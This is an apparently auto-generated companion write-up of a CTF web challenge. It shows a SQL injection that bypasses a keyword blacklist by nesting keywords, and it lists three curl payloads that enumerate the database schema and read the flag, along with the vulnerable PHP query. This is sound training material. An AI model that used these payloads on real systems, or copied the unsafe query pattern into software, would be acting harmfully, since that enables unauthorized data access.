# If you have no time, just don't wait

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E8882CA1D98C7D24`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/26 - IfYouHaveNoTimeJustDon'tWait/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/26%20-%20IfYouHaveNoTimeJustDon'tWait/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

This site promises to give me a flag, but I'd have to wait too long... A "Coming Soon" site with a form to subscribe via email. The backend inserts the email into a MySQL database and the flag is stored in a hidden table.

## Concept

The backend applies a blacklist using preg_replace: By inserting a blocked keyword inside itself, after removal the original keyword can remain: To bypass the flag token in table/column names, use flFLAGag (the FLAG portion is removed, leaving flag).

## Objective

Reproduce the documented solution for If you have no time, just don't wait and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Initial reconnaissance
- 2. Vulnerability — SQLi with bypassable blacklist
- 3. Exploit
- 3. Exploit (command 2)

## Tools

curl

## Phases

### recon: 1. Initial reconnaissance

The source is available at database.php?show_source. The query is: User input is inserted directly into the query → SQL Injection.

```php
$query = "SELECT email FROM emails WHERE email = '$email'";
```

**Expected:** show_source.

### exploitation: 2. Vulnerability — SQLi with bypassable blacklist

The backend applies a blacklist using preg_replace: By inserting a blocked keyword inside itself, after removal the original keyword can remain: To bypass the flag token in table/column names, use flFLAGag (the FLAG portion is removed, leaving flag).

```php
$blacklist = array('SELECT','INSERT','UNION','DELETE','ALL','WHERE','FROM','FLAG','LIMIT','OFFSET');
foreach ($blacklist as $blocked){
    $email = preg_replace("/$blocked/i", '', $email);
}
```

### exploitation: 3. Exploit

Step 1 — enumerate tables: Result: emails, qua_trovi_la_tua_flag, ... Step 2 — enumerate columns (use hex for the table name to avoid quote issues): Result: la_flag_sta_qua Step 3 — read the flag (bypass flag using flFLAGag, use backticks for the table name):

```bash
curl -s -X POST "http://no-time.challs.olicyber.it/database.php" \
  -d "email=' AND 1=2 UNUNIONION SESELECTLECT group_concat(table_name) FRFROMOM information_schema.tables-- -"
```

### exploitation: 3. Exploit (command 2)

Step 1 — enumerate tables: Result: emails, qua_trovi_la_tua_flag, ... Step 2 — enumerate columns (use hex for the table name to avoid quote issues): Result: la_flag_sta_qua Step 3 — read the flag (bypass flag using flFLAGag, use backticks for the table name):

```bash
curl -s -X POST "http://no-time.challs.olicyber.it/database.php" \
  -d "email=' AND 1=2 UNUNIONION SESELECTLECT group_concat(column_name) FRFROMOM information_schema.columns WHERWHEREE table_name=0x7175615f74726f76695f6c615f7475615f666c6167-- -"
```

### exploitation: 3. Exploit (command 3)

Step 1 — enumerate tables: Result: emails, qua_trovi_la_tua_flag, ... Step 2 — enumerate columns (use hex for the table name to avoid quote issues): Result: la_flag_sta_qua Step 3 — read the flag (bypass flag using flFLAGag, use backticks for the table name):

```bash
curl -s -X POST "http://no-time.challs.olicyber.it/database.php" \
  -d "email=' AND 1=2 UNUNIONION SESELECTLECT la_flFLAGag_sta_qua FRFROMOM \`qua_trovi_la_tua_flFLAGag\`-- -"
```

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/26 - IfYouHaveNoTimeJustDon'tWait/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/26%20-%20IfYouHaveNoTimeJustDon'tWait/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
